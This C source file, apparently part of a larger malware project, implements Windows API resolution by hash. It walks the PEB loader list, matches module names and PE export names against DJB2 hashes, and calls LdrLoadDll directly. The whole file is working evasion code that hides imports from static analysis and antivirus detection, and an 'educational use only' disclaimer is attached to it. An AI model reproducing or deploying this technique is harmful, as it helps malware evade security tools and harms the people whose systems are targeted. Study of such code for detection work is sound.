/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "resolver.h"
#include <string.h>


#if defined(__GNUC__) && defined(__x86_64__)
static void *RslrReadPEB(void) {
    void *peb;
    __asm__ __volatile__ (
        "{movq %%gs:0x60, %0|mov %0, gs:[0x60]}"
        : "=r" (peb)
        :
        : "memory"
    );
    return peb;
}
#elif defined(_MSC_VER) && defined(_M_X64)
#include <intrin.h>
static void *RslrReadPEB(void) {
    return (void *)__readgsqword(0x60);
}
#else
#error "resolver: unsupported compiler/architecture"
#endif


#define PEB_OFF_LDR                0x18
#define LDR_OFF_INMEMORY_LIST      0x20
#define ENTRY_OFF_DLLBASE          0x20
#define ENTRY_OFF_BASENAME_LEN     0x48
#define ENTRY_OFF_BASENAME_BUF     0x50


DWORD RslrHash(const char *str) {
    DWORD h = 5381;
    while (*str)
        h = ((h << 5) + h) + (BYTE)*str++;
    return h;
}

static DWORD RslrHashWideI(const WCHAR *str, USHORT byteLen) {
    DWORD h = 5381;
    USHORT count = byteLen / sizeof(WCHAR);
    for (USHORT i = 0; i < count; i++) {
        BYTE c = (BYTE)(str[i] & 0xFF);
        if (c >= 'A' && c <= 'Z')
            c += 0x20;
        h = ((h << 5) + h) + c;
    }
    return h;
}


HMODULE RslrGetModule(DWORD moduleHash) {
    BYTE *peb = (BYTE *)RslrReadPEB();
    if (!peb) return NULL;

    BYTE *ldr = *(BYTE **)(peb + PEB_OFF_LDR);
    if (!ldr) return NULL;

    LIST_ENTRY *head = (LIST_ENTRY *)(ldr + LDR_OFF_INMEMORY_LIST);
    LIST_ENTRY *curr = head->Flink;

    while (curr != head) {
        PVOID  dllBase    = *(PVOID *)((BYTE *)curr + ENTRY_OFF_DLLBASE);
        USHORT nameLen    = *(USHORT *)((BYTE *)curr + ENTRY_OFF_BASENAME_LEN);
        WCHAR *nameBuffer = *(WCHAR **)((BYTE *)curr + ENTRY_OFF_BASENAME_BUF);

        if (dllBase && nameBuffer && nameLen > 0) {
            if (RslrHashWideI(nameBuffer, nameLen) == moduleHash)
                return (HMODULE)dllBase;
        }

        curr = curr->Flink;
    }

    return NULL;
}


FARPROC RslrGetExport(HMODULE hModule, DWORD funcHash) {
    if (!hModule) return NULL;

    BYTE *base = (BYTE *)hModule;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE)
        return NULL;

    IMAGE_NT_HEADERS *nt = (IMAGE_NT_HEADERS *)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE)
        return NULL;

    IMAGE_DATA_DIRECTORY *expDir =
        &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    DWORD expRva  = expDir->VirtualAddress;
    DWORD expSize = expDir->Size;
    if (!expRva)
        return NULL;

    IMAGE_EXPORT_DIRECTORY *exp = (IMAGE_EXPORT_DIRECTORY *)(base + expRva);

    DWORD *names    = (DWORD *)(base + exp->AddressOfNames);
    WORD  *ordinals = (WORD  *)(base + exp->AddressOfNameOrdinals);
    DWORD *funcs    = (DWORD *)(base + exp->AddressOfFunctions);

    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        const char *name = (const char *)(base + names[i]);
        if (RslrHash(name) != funcHash)
            continue;

        DWORD funcRva = funcs[ordinals[i]];

        if (funcRva >= expRva && funcRva < expRva + expSize)
            return NULL;

        return (FARPROC)(base + funcRva);
    }

    return NULL;
}


HMODULE g_rslr_ntdll    = NULL;
HMODULE g_rslr_kernel32 = NULL;
HMODULE g_rslr_advapi32 = NULL;

static bool g_rslr_initialized = false;


FARPROC RslrResolve(DWORD moduleHash, DWORD funcHash) {
    HMODULE hMod = NULL;

    if (g_rslr_initialized) {
        if (moduleHash == H_MOD_NTDLL)
            hMod = g_rslr_ntdll;
        else if (moduleHash == H_MOD_KERNEL32)
            hMod = g_rslr_kernel32;
        else if (moduleHash == H_MOD_ADVAPI32)
            hMod = g_rslr_advapi32;
    }

    if (!hMod)
        hMod = RslrGetModule(moduleHash);

    if (!hMod)
        return NULL;

    return RslrGetExport(hMod, funcHash);
}


typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWCHAR Buffer;
} RSLR_UNICODE_STRING;

typedef NTSTATUS (NTAPI *fnLdrLoadDll)(
    PWSTR               SearchPath,
    PULONG              DllCharacteristics,
    RSLR_UNICODE_STRING *DllName,
    PVOID               *BaseAddress
);

HMODULE RslrLoadModule(const WCHAR *dllName) {
    HMODULE hNtdll = g_rslr_ntdll;
    if (!hNtdll)
        hNtdll = RslrGetModule(H_MOD_NTDLL);
    if (!hNtdll)
        return NULL;

    fnLdrLoadDll pLdrLoadDll =
        (fnLdrLoadDll)(void *)RslrGetExport(hNtdll, H_FN_LDRLOADDLL);
    if (!pLdrLoadDll)
        return NULL;

    USHORT len = 0;
    while (dllName[len]) len++;

    RSLR_UNICODE_STRING ustr;
    ustr.Length        = len * sizeof(WCHAR);
    ustr.MaximumLength = (len + 1) * sizeof(WCHAR);
    ustr.Buffer        = (PWCHAR)dllName;

    PVOID baseAddress = NULL;
    NTSTATUS status = pLdrLoadDll(NULL, NULL, &ustr, &baseAddress);

    if (status != 0)
        return NULL;

    return (HMODULE)baseAddress;
}


bool RslrInit(void) {
    if (g_rslr_initialized)
        return true;

    g_rslr_ntdll    = RslrGetModule(H_MOD_NTDLL);
    g_rslr_kernel32 = RslrGetModule(H_MOD_KERNEL32);
    g_rslr_advapi32 = RslrGetModule(H_MOD_ADVAPI32);

    if (!g_rslr_ntdll || !g_rslr_kernel32)
        return false;

    g_rslr_initialized = true;
    return true;
}


void RslrCleanup(void) {
    g_rslr_ntdll       = NULL;
    g_rslr_kernel32    = NULL;
    g_rslr_advapi32    = NULL;
    g_rslr_initialized = false;
}
